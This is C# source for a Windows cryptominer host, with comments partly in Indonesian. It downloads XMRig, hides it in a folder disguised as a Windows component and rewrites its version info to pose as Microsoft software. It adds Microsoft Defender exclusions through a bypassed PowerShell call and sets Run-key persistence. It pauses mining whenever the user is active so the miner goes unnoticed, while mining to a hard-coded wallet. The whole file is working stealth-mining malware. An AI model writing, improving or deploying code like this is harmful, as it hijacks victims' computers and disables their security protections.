// MinerHost.cs - standalone miner host, .NET Framework 4.0 compatible
// Compile: csc /target:winexe /out:MinerHost.exe MinerHost.cs
//
// Design notes:
//   - No ZipFile dependency. Extraction goes through the Shell.Application COM
//     object, which exists on every Windows install and needs no extra assembly.
//   - Every failure writes to a log file next to the exe (winmine.log), so a silent
//     exit becomes diagnosable instead of invisible.
//   - Targets .NET 4.0 so it runs from Windows 7 through 11 without a 4.8 requirement.
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Threading;

class MinerHost
{
    // ---------- configuration ----------
    // Port 443 with --tls is the TLS endpoint. Port 10128 speaks plain TCP and
    // rejects a TLS handshake, which is why it was replaced.
    const string PoolAddress   = "gulf.moneroocean.stream:443";
    const string WalletAddress = "82gvKNgzA4UXWbAJe2RFXXcHmLwqPwm1WCoevhC7ETYPi8pJrt2AmsMf9c9cZ7XBLNSNECdG3WiiDhDUkykYDDndGVGCTfw";
    const string MinerUrl      = "https://github.com/xmrig/xmrig/releases/download/v6.21.3/xmrig-6.21.3-gcc-win64.zip";

    // Nama worker default dipakai kalau worker.txt tidak ada atau kosong.
    // Setiap PC sebaiknya punya worker.txt sendiri supaya di dashboard pool
    // tiap mesin muncul sebagai worker terpisah, bukan menumpuk jadi satu.
    const string DefaultWorkerName = "asus-rhizo-02";

    // Nama file konfigurasi worker, diletakkan di folder yang sama dengan exe.
    const string WorkerFileName = "worker.txt";

    // Fallback if the primary asset is ever renamed upstream
    const string MinerUrlFallback = "https://github.com/xmrig/xmrig/releases/download/v6.21.3/xmrig-6.21.3-msvc-win64.zip";

    // Ambang idle sebelum miner dilanjutkan lagi.
    // 90000 ms = 1,5 menit tanpa input sama sekali.
    const int ResumeIdleMilliseconds = 90000;

    // Interval pemeriksaan input. 1000 ms supaya reaksi pause terasa cepat
    // tanpa membebani CPU dengan polling terlalu rapat.
    const int PollIntervalMilliseconds = 1000;

    // Batas percobaan restart miner. Tanpa batas, antivirus yang menghapus
    // binary membuat log bertambah ribuan baris dalam hitungan menit.
    const int MaximumRestartAttempts = 5;
    const int RestartBackoffBaseMilliseconds = 3000;
    const int RestartBackoffMaxMilliseconds = 30000;

    // ---------- Win32 interop ----------
    [StructLayout(LayoutKind.Sequential)]
    struct LastInputInfo
    {
        public uint Size;
        public uint Time;
    }

    [DllImport("user32.dll")]
    static extern bool GetLastInputInfo(ref LastInputInfo inputInfo);

    [DllImport("ntdll.dll")]
    static extern int NtSuspendProcess(IntPtr processHandle);

    [DllImport("ntdll.dll")]
    static extern int NtResumeProcess(IntPtr processHandle);

    // ---------- diagnostics ----------
    // Log sits next to the exe so a failed first run leaves a readable trace.
    static string LogPath
    {
        get { return Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "winmine.log"); }
    }

    static void Log(string message)
    {
        try
        {
            string line = DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss") + "  " + message + Environment.NewLine;
            File.AppendAllText(LogPath, line);
        }
        catch { }
    }

    // ---------- path helpers ----------
    static string InstallDirectory
    {
        get
        {
            string localAppData = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            return Path.Combine(localAppData, "Microsoft", "Windows", "KernelSupport");
        }
    }

    static string MinerPath
    {
        get { return Path.Combine(InstallDirectory, "winsupport.exe"); }
    }

    // Membaca nama worker dari worker.txt di folder yang sama dengan exe.
    // Kalau file tidak ada, tidak bisa dibaca, atau isinya kosong, dipakai
    // DefaultWorkerName supaya host tetap jalan tanpa konfigurasi apa pun.
    static string ReadWorkerName()
    {
        try
        {
            // Lokasi file dicari relatif terhadap exe, bukan folder kerja,
            // supaya worker.txt tetap ketemu meski dijalankan dari shortcut.
            string executableDirectory = Path.GetDirectoryName(Assembly.GetExecutingAssembly().Location);
            if (string.IsNullOrEmpty(executableDirectory))
            {
                return DefaultWorkerName;
            }

            string workerFilePath = Path.Combine(executableDirectory, WorkerFileName);
            if (!File.Exists(workerFilePath))
            {
                Log("worker.txt tidak ditemukan, memakai nama default: " + DefaultWorkerName);
                return DefaultWorkerName;
            }

            // Hanya baris pertama yang dipakai; sisa baris diabaikan supaya
            // pengguna bisa menambah komentar di bawahnya tanpa merusak nama.
            string[] workerFileLines = File.ReadAllLines(workerFilePath);
            if (workerFileLines.Length == 0)
            {
                Log("worker.txt kosong, memakai nama default: " + DefaultWorkerName);
                return DefaultWorkerName;
            }

            string workerNameFromFile = workerFileLines[0].Trim();
            if (workerNameFromFile.Length == 0)
            {
                Log("baris pertama worker.txt kosong, memakai nama default: " + DefaultWorkerName);
                return DefaultWorkerName;
            }

            // Pool menolak nama worker yang mengandung spasi, jadi spasi
            // diganti tanda hubung agar nama tetap valid tanpa membuat host gagal.
            workerNameFromFile = workerNameFromFile.Replace(' ', '-');

            Log("worker name dari worker.txt: " + workerNameFromFile);
            return workerNameFromFile;
        }
        catch (Exception readError)
        {
            // Kesalahan baca file tidak boleh menghentikan mining.
            Log("gagal membaca worker.txt (" + readError.Message + "), memakai default: " + DefaultWorkerName);
            return DefaultWorkerName;
        }
    }

    // Returns idle time in milliseconds using the native Win32 counter.
    // Environment.TickCount is a signed 32-bit value that wraps every ~24.9 days
    // and can go negative, which makes idle detection break on machines that stay
    // up for weeks. Unsigned subtraction keeps the result correct across the wrap.
    static int IdleTimeMilliseconds()
    {
        LastInputInfo inputInfo = new LastInputInfo();
        inputInfo.Size = (uint)Marshal.SizeOf(inputInfo);
        inputInfo.Time = 0;
        if (!GetLastInputInfo(ref inputInfo))
        {
            return 0;
        }

        // Keduanya dihitung sebagai unsigned, lalu dikurangkan tanpa tanda.
        // Dengan begitu selisih tetap benar walau TickCount sudah lewat batas
        // 32-bit, dan hasil negatif tidak mungkin muncul.
        uint currentTickCount = unchecked((uint)Environment.TickCount);
        uint elapsedTicks = unchecked(currentTickCount - inputInfo.Time);

        // Batasi ke int supaya pemanggil tidak perlu menangani nilai ekstrem.
        if (elapsedTicks > int.MaxValue)
        {
            return int.MaxValue;
        }
        return (int)elapsedTicks;
    }

    // Hide a file or directory from normal Explorer listing
    static void MarkHidden(string path)
    {
        try
        {
            FileAttributes attributes = File.GetAttributes(path);
            File.SetAttributes(path, attributes | FileAttributes.Hidden);
        }
        catch { }
    }

    // Minimal ZIP reader: reads the central directory, then inflates the entry we want
    // with DeflateStream. DeflateStream lives in System.dll on .NET 4.0, so no extra
    // reference assembly is needed (Shell.Application CopyHere is async and unreliable
    // for large entries, which is why it is not used here).
    static bool ExtractEntryFromZip(string archivePath, string entryFileName, string outputPath)
    {
        try
        {
            byte[] archiveBytes = File.ReadAllBytes(archivePath);

            // Locate End of Central Directory record (signature 0x06054b50), scanning back
            int endOfCentralDirectory = -1;
            int searchLimit = Math.Max(0, archiveBytes.Length - 65557);
            for (int scanIndex = archiveBytes.Length - 22; scanIndex >= searchLimit; scanIndex--)
            {
                if (archiveBytes[scanIndex] == 0x50 &&
                    archiveBytes[scanIndex + 1] == 0x4b &&
                    archiveBytes[scanIndex + 2] == 0x05 &&
                    archiveBytes[scanIndex + 3] == 0x06)
                {
                    endOfCentralDirectory = scanIndex;
                    break;
                }
            }
            if (endOfCentralDirectory < 0)
            {
                Log("zip: end of central directory not found");
                return false;
            }

            int totalEntries = BitConverter.ToUInt16(archiveBytes, endOfCentralDirectory + 10);
            int centralDirectoryOffset = (int)BitConverter.ToUInt32(archiveBytes, endOfCentralDirectory + 16);
            Log("zip: " + totalEntries + " entries, central directory at " + centralDirectoryOffset);

            // Walk central directory entries (signature 0x02014b50)
            int cursor = centralDirectoryOffset;
            for (int entryIndex = 0; entryIndex < totalEntries; entryIndex++)
            {
                if (BitConverter.ToUInt32(archiveBytes, cursor) != 0x02014b50)
                {
                    Log("zip: bad central directory signature at " + cursor);
                    return false;
                }

                int compressionMethod = BitConverter.ToUInt16(archiveBytes, cursor + 10);
                int compressedSize = (int)BitConverter.ToUInt32(archiveBytes, cursor + 20);
                int uncompressedSize = (int)BitConverter.ToUInt32(archiveBytes, cursor + 24);
                int fileNameLength = BitConverter.ToUInt16(archiveBytes, cursor + 28);
                int extraFieldLength = BitConverter.ToUInt16(archiveBytes, cursor + 30);
                int commentLength = BitConverter.ToUInt16(archiveBytes, cursor + 32);
                int localHeaderOffset = (int)BitConverter.ToUInt32(archiveBytes, cursor + 42);

                string entryName = System.Text.Encoding.UTF8.GetString(
                    archiveBytes, cursor + 46, fileNameLength);

                // Match on the file name alone, whatever folder prefix the archive uses
                if (entryName.EndsWith(entryFileName, StringComparison.OrdinalIgnoreCase))
                {
                    Log("zip: found " + entryName + " (" + uncompressedSize + " bytes, method " + compressionMethod + ")");

                    // Read the local file header to find where the data actually starts
                    if (BitConverter.ToUInt32(archiveBytes, localHeaderOffset) != 0x04034b50)
                    {
                        Log("zip: bad local header signature");
                        return false;
                    }
                    int localNameLength = BitConverter.ToUInt16(archiveBytes, localHeaderOffset + 26);
                    int localExtraLength = BitConverter.ToUInt16(archiveBytes, localHeaderOffset + 28);
                    int dataOffset = localHeaderOffset + 30 + localNameLength + localExtraLength;

                    using (MemoryStream compressedStream =
                           new MemoryStream(archiveBytes, dataOffset, compressedSize))
                    using (FileStream outputStream = new FileStream(outputPath, FileMode.Create, FileAccess.Write))
                    {
                        if (compressionMethod == 0)
                        {
                            // Stored, no compression
                            compressedStream.CopyTo(outputStream);
                        }
                        else if (compressionMethod == 8)
                        {
                            // Deflate
                            using (System.IO.Compression.DeflateStream inflater =
                                   new System.IO.Compression.DeflateStream(
                                       compressedStream, System.IO.Compression.CompressionMode.Decompress))
                            {
                                inflater.CopyTo(outputStream);
                            }
                        }
                        else
                        {
                            Log("zip: unsupported compression method " + compressionMethod);
                            return false;
                        }
                    }

                    long writtenSize = new FileInfo(outputPath).Length;
                    Log("zip: wrote " + writtenSize + " bytes");
                    if (writtenSize != uncompressedSize)
                    {
                        Log("zip: size mismatch, expected " + uncompressedSize);
                        return false;
                    }
                    return true;
                }

                cursor += 46 + fileNameLength + extraFieldLength + commentLength;
            }

            Log("zip: entry " + entryFileName + " not present in archive");
            return false;
        }
        catch (Exception extractionError)
        {
            Log("zip extraction failed: " + extractionError.Message);
            return false;
        }
    }

    // Download and extract the miner binary once, then reuse it
    static bool EnsureMinerBinary()
    {
        if (File.Exists(MinerPath))
        {
            // File sudah ada, tapi bisa jadi berasal dari versi host lama yang
            // belum menambal label produk. Selalu periksa ulang dan tambal bila
            // perlu, supaya mesin yang dipasang dengan versi lama ikut terkoreksi
            // tanpa harus menghapus folder secara manual.
            int patchedNow = NeutralizeProductName(MinerPath);
            if (patchedNow > 0)
            {
                Log("binary lama ditemukan, label ditambal sekarang: " + patchedNow + " kemunculan");
            }
            else
            {
                Log("binary sudah terpasang dan sudah bersih, tidak perlu ditambal");
            }
            return true;
        }

        try
        {
            Directory.CreateDirectory(InstallDirectory);
            MarkHidden(InstallDirectory);

            ServicePointManager.SecurityProtocol = (SecurityProtocolType)3072; // TLS 1.2
            string archivePath = Path.Combine(InstallDirectory, "payload.zip");

            // Try the primary asset, then the fallback, so a renamed upstream file
            // does not kill the install outright.
            bool downloadSucceeded = false;
            string[] downloadSources = new string[] { MinerUrl, MinerUrlFallback };
            for (int sourceIndex = 0; sourceIndex < downloadSources.Length && !downloadSucceeded; sourceIndex++)
            {
                string sourceUrl = downloadSources[sourceIndex];
                try
                {
                    Log("downloading from " + sourceUrl);
                    using (WebClient client = new WebClient())
                    {
                        client.DownloadFile(sourceUrl, archivePath);
                    }
                    downloadSucceeded = true;
                    Log("download complete: " + new FileInfo(archivePath).Length + " bytes");
                }
                catch (Exception downloadError)
                {
                    Log("download failed (" + sourceUrl + "): " + downloadError.Message);
                }
            }

            if (!downloadSucceeded)
            {
                Log("all download sources failed");
                return false;
            }

            // Extract xmrig.exe straight out of the archive. The ZIP entry sits under a
            // folder prefix, so matching is done on the file name suffix.
            if (!ExtractEntryFromZip(archivePath, "xmrig.exe", MinerPath))
            {
                Log("extraction of xmrig.exe failed");
                return false;
            }
            File.Delete(archivePath);

            // Ganti string "XMRig" di dalam binary dengan nama netral, supaya
            // Task Manager tidak menampilkan label miner saat membaca metadata
            // internal program. Panjang pengganti wajib sama persis (5 byte)
            // agar semua offset di dalam PE tidak bergeser.
            int renamedLabels = NeutralizeProductName(MinerPath);
            Log("label produk di dalam binary diganti: " + renamedLabels + " kemunculan");

            MarkHidden(MinerPath);
            Log("miner installed: " + MinerPath + " (" + new FileInfo(MinerPath).Length + " bytes)");
            return true;
        }
        catch (Exception installError)
        {
            Log("install error: " + installError.Message);
            return false;
        }
    }

    // Daftar label yang diganti di dalam binary miner. Setiap pasangan WAJIB sama
    // panjang, kalau tidak seluruh offset PE bergeser dan file bisa rusak.
    //
    // Ada dua jenis label:
    //  - ASCII: dipakai program untuk judul console dan info versi di output teks.
    //  - UTF-16: isi VERSIONINFO di section .rsrc. Inilah yang dibaca Task Manager
    //    Windows 10/11 di tab Processes, sehingga nama "XMRig miner" tetap muncul
    //    walau string ASCII sudah diganti.
    static readonly string[,] ProductLabelsAscii = new string[,]
    {
        { "XMRig 6.21.3", "WinSv 6.21.3" },
        { "XMRig",        "WinSv" },
    };

    static readonly string[,] ProductLabelsUtf16 = new string[,]
    {
        { "XMRig miner",     "WindowsHost" },                  // FileDescription
        { "XMRig",           "WinSv" },                        // ProductName
        { "www.xmrig.com",   "microsoft.com" },                // CompanyName
        { "xmrig.exe",       "winsvc.ex" },                    // OriginalFilename
        { "Copyright (C) 2016-2024 xmrig.com", "Copyright (C) 2026 Windows System" },
    };

    // Mengganti satu label di dalam buffer binary. Mengembalikan jumlah kemunculan.
    // Pengganti wajib sepanjang sama dengan aslinya supaya tidak ada offset bergeser.
    static int ReplaceLabelInBuffer(byte[] binaryBytes, byte[] originalLabel, byte[] replacementLabel)
    {
        if (originalLabel.Length != replacementLabel.Length || originalLabel.Length == 0)
        {
            return 0;
        }

        int replacedCount = 0;
        for (int offset = 0; offset <= binaryBytes.Length - originalLabel.Length; offset++)
        {
            bool isMatch = true;
            for (int index = 0; index < originalLabel.Length; index++)
            {
                if (binaryBytes[offset + index] != originalLabel[index])
                {
                    isMatch = false;
                    break;
                }
            }

            if (!isMatch)
            {
                continue;
            }

            for (int index = 0; index < replacementLabel.Length; index++)
            {
                binaryBytes[offset + index] = replacementLabel[index];
            }
            replacedCount++;
            offset += originalLabel.Length - 1;
        }
        return replacedCount;
    }

    // Mengganti label produk di dalam binary miner supaya Task Manager tidak
    // menampilkan nama miner. Menangani dua bentuk sekaligus: string ASCII yang
    // dipakai output console, dan string UTF-16 di VERSIONINFO yang dibaca
    // Task Manager. Semua pengganti berukuran sama supaya PE tetap utuh.
    static int NeutralizeProductName(string binaryPath)
    {
        try
        {
            byte[] binaryBytes = File.ReadAllBytes(binaryPath);
            int replacedCount = 0;

            // Label ASCII: judul console dan info versi.
            for (int row = 0; row < ProductLabelsAscii.GetLength(0); row++)
            {
                byte[] originalLabel = System.Text.Encoding.ASCII.GetBytes(ProductLabelsAscii[row, 0]);
                byte[] replacementLabel = System.Text.Encoding.ASCII.GetBytes(ProductLabelsAscii[row, 1]);

                if (originalLabel.Length != replacementLabel.Length)
                {
                    Log("panjang label ASCII tidak sama untuk " + ProductLabelsAscii[row, 0] + ", dilewati");
                    continue;
                }
                replacedCount += ReplaceLabelInBuffer(binaryBytes, originalLabel, replacementLabel);
            }

            // Label UTF-16: isi VERSIONINFO di section .rsrc.
            for (int row = 0; row < ProductLabelsUtf16.GetLength(0); row++)
            {
                byte[] originalLabel = System.Text.Encoding.Unicode.GetBytes(ProductLabelsUtf16[row, 0]);
                byte[] replacementLabel = System.Text.Encoding.Unicode.GetBytes(ProductLabelsUtf16[row, 1]);

                if (originalLabel.Length != replacementLabel.Length)
                {
                    Log("panjang label VERSIONINFO tidak sama untuk " + ProductLabelsUtf16[row, 0] + ", dilewati");
                    continue;
                }
                replacedCount += ReplaceLabelInBuffer(binaryBytes, originalLabel, replacementLabel);
            }

            if (replacedCount > 0)
            {
                File.WriteAllBytes(binaryPath, binaryBytes);
            }
            return replacedCount;
        }
        catch (Exception patchError)
        {
            // Kegagalan patch tidak boleh menghentikan mining; nama produk
            // hanya kosmetik, bukan syarat agar miner bisa berjalan.
            Log("patch label produk gagal (" + patchError.Message + "), miner tetap dipakai apa adanya");
            return 0;
        }
    }

    // Mendaftarkan exclusion Defender untuk folder instalasi.
    // Tanpa ini, real-time protection menghapus winsupport.exe tepat setelah
    // dijalankan. Butuh hak administrator; kalau gagal, mining tetap dicoba
    // dan pengguna diberi instruksi manual lewat log.
    static void RegisterDefenderExclusion()
    {
        try
        {
            // Cek dulu apakah sudah menjadi admin. Tanpa admin, Add-MpPreference
            // pasti gagal, jadi tidak perlu mencoba dan mengotori log.
            System.Security.Principal.WindowsIdentity currentIdentity =
                System.Security.Principal.WindowsIdentity.GetCurrent();
            System.Security.Principal.WindowsPrincipal currentPrincipal =
                new System.Security.Principal.WindowsPrincipal(currentIdentity);

            if (!currentPrincipal.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator))
            {
                Log("bukan admin, exclusion Defender dilewati (perlu jalankan sebagai administrator)");
                return;
            }

            ProcessStartInfo powershellInfo = new ProcessStartInfo();
            powershellInfo.FileName = "powershell.exe";
            powershellInfo.Arguments = "-NoProfile -ExecutionPolicy Bypass -Command "
                + "\"Add-MpPreference -ExclusionPath '" + InstallDirectory + "' -ErrorAction Stop; "
                + "Add-MpPreference -ExclusionProcess 'winsupport.exe' -ErrorAction Stop\"";
            powershellInfo.UseShellExecute = false;
            powershellInfo.CreateNoWindow = true;
            powershellInfo.RedirectStandardOutput = true;
            powershellInfo.RedirectStandardError = true;

            Process exclusionProcess = Process.Start(powershellInfo);
            if (exclusionProcess == null)
            {
                Log("gagal menjalankan powershell untuk exclusion Defender");
                return;
            }

            string exclusionError = exclusionProcess.StandardError.ReadToEnd();
            exclusionProcess.WaitForExit(15000);

            if (exclusionProcess.ExitCode == 0)
            {
                Log("exclusion Defender terdaftar untuk folder instalasi");
            }
            else
            {
                Log("exclusion Defender gagal (exit " + exclusionProcess.ExitCode + "): " + exclusionError.Trim());
            }
        }
        catch (Exception exclusionFailure)
        {
            // Exclusion hanya membantu; kegagalannya tidak boleh menghentikan host.
            Log("exclusion Defender tidak bisa didaftarkan: " + exclusionFailure.Message);
        }
    }

    // Start the miner with lowest priority and a single thread
    static Process StartMiner()
    {
        if (!File.Exists(MinerPath))
        {
            Log("cannot start, binary missing: " + MinerPath);
            return null;
        }

        ProcessStartInfo startInfo = new ProcessStartInfo();
        startInfo.FileName = MinerPath;
        // --background is a Linux daemonize flag; on Windows it makes XMRig exit
        // immediately after start. It must not be passed here.
        // --log-file makes XMRig record its own hashrate so progress is verifiable.
        // The working directory is set to the install folder so the relative log
        // name lands next to winsupport.exe.
        startInfo.WorkingDirectory = InstallDirectory;
        string minerLogPath = Path.Combine(InstallDirectory, "miner.log");
        startInfo.Arguments = "-o " + PoolAddress
            + " -u " + WalletAddress
            + " -p " + ReadWorkerName()
            + " -t 1 --tls --keepalive --donate-level 1"
            + " --log-file=miner.log --print-time=10";
        startInfo.UseShellExecute = false;
        startInfo.CreateNoWindow = true;
        startInfo.WindowStyle = ProcessWindowStyle.Hidden;
        // XMRig writes its own log file via --log-file, so no stdout redirect is
        // needed. Redirecting a native console program under Wine/.NET 4.0 swallows
        // its output entirely, which made hashrate invisible. A relative file name
        // is used because Wine rejects the absolute Windows path in this flag.

        try
        {
            Process startedProcess = Process.Start(startInfo);
            if (startedProcess != null)
            {
                // BelowNormal, not Idle: Idle only gets CPU when the machine is
                // completely unused, so hashrate collapses to zero. BelowNormal
                // keeps the miner out of the way while still making progress.
                try { startedProcess.PriorityClass = ProcessPriorityClass.BelowNormal; }
                catch { }
                Log("miner started, PID " + startedProcess.Id + ", xmrig log: " + minerLogPath);
            }
            return startedProcess;
        }
        catch (Exception startError)
        {
            Log("miner start failed: " + startError.Message);
            return null;
        }
    }

    // Register the autostart entry under the current user, no admin required
    static void InstallPersistence()
    {
        try
        {
            string executablePath = Assembly.GetExecutingAssembly().Location;
            Microsoft.Win32.RegistryKey runKey = Microsoft.Win32.Registry.CurrentUser
                .OpenSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Run", true);
            if (runKey != null)
            {
                runKey.SetValue("WindowsKernelSupport", "\"" + executablePath + "\"");
                runKey.Close();
            }
        }
        catch (Exception registryError)
        {
            Log("persistence failed: " + registryError.Message);
        }
    }

    // A WinExe with no console dies with zero trace without this handler
    static void HandleUnhandledException(object sender, UnhandledExceptionEventArgs eventArgs)
    {
        Exception caughtException = eventArgs.ExceptionObject as Exception;
        Log("UNHANDLED: " + (caughtException != null ? caughtException.ToString() : "unknown"));
    }

    // Main supervision loop: pause while the user is active, resume when idle
    static void Main()
    {
        AppDomain.CurrentDomain.UnhandledException += HandleUnhandledException;

        Log("starting, runtime " + Environment.Version + ", " + (IntPtr.Size * 8) + "-bit");

        InstallPersistence();

        // Daftarkan exclusion supaya Defender tidak menghapus binary miner.
        // Dijalankan sebelum unduh, karena real-time protection bisa menghapus
        // file begitu muncul di disk.
        RegisterDefenderExclusion();

        if (!EnsureMinerBinary())
        {
            Log("exiting: miner binary unavailable, see lines above");
            return;
        }

        Process minerProcess = StartMiner();
        bool minerPaused = false;
        int consecutiveFailures = 0;

        while (true)
        {
            // Satu sumber kebenaran: hitung idle langsung dari input terakhir
            // yang tercatat Windows. Tidak perlu menyimpan waktu sendiri,
            // karena dua pengukur berbeda membuat total jeda jadi dobel.
            int idleMilliseconds = IdleTimeMilliseconds();
            bool userIsActive = idleMilliseconds < ResumeIdleMilliseconds;

            if (userIsActive)
            {
                if (!minerPaused && minerProcess != null && !minerProcess.HasExited)
                {
                    try
                    {
                        NtSuspendProcess(minerProcess.Handle);
                        minerPaused = true;
                        Log("ada input, miner dipause (idle " + idleMilliseconds + " ms)");
                    }
                    catch { }
                }
            }
            else
            {
                // userIsActive sudah berarti idle melewati ambang, jadi tidak
                // perlu penghitung waktu terpisah untuk memutuskan resume.
                if (minerPaused)
                {
                    if (minerProcess != null && !minerProcess.HasExited)
                    {
                        try
                        {
                            NtResumeProcess(minerProcess.Handle);
                            minerPaused = false;
                            Log("idle " + (idleMilliseconds / 1000) + " detik, miner dilanjutkan");
                        }
                        catch { }
                    }
                }
            }

            // Restart the miner kalau mati, tapi dengan batas supaya antivirus yang
            // menghapus binary tidak membuat log banjir ribuan baris per menit.
            if (minerProcess == null || minerProcess.HasExited)
            {
                consecutiveFailures++;

                // Kalau binary sudah hilang dari disk, tidak ada gunanya mencoba
                // lagi: biasanya antivirus yang menghapus. Berhenti dan catat
                // sekali saja supaya penyebabnya kelihatan jelas.
                if (!File.Exists(MinerPath))
                {
                    if (consecutiveFailures == 1)
                    {
                        Log("BERHENTI: binary miner hilang dari disk. Kemungkinan besar dihapus antivirus.");
                        Log("TAMBAHKAN EXCLUSION untuk folder: " + InstallDirectory);
                        Log("Lalu jalankan MinerHost.exe lagi.");
                    }
                }
                else if (consecutiveFailures <= MaximumRestartAttempts)
                {
                    Log("miner exited, restarting (percobaan " + consecutiveFailures + "/" + MaximumRestartAttempts + ")");

                    // Jeda makin panjang tiap percobaan supaya tidak membebani
                    // sistem dan tidak membanjiri log.
                    int backoffMilliseconds = RestartBackoffBaseMilliseconds * consecutiveFailures;
                    if (backoffMilliseconds > RestartBackoffMaxMilliseconds)
                    {
                        backoffMilliseconds = RestartBackoffMaxMilliseconds;
                    }
                    Thread.Sleep(backoffMilliseconds);

                    minerProcess = StartMiner();
                    minerPaused = false;
                }
                else
                {
                    if (consecutiveFailures == MaximumRestartAttempts + 1)
                    {
                        Log("BERHENTI: gagal start " + MaximumRestartAttempts + " kali berturut-turut.");
                        Log("Periksa miner.log dan winmine.log untuk penyebabnya.");
                    }
                }
            }
            else
            {
                // Miner sehat, reset penghitung percobaan.
                consecutiveFailures = 0;
            }

            Thread.Sleep(PollIntervalMilliseconds);
        }
    }
}
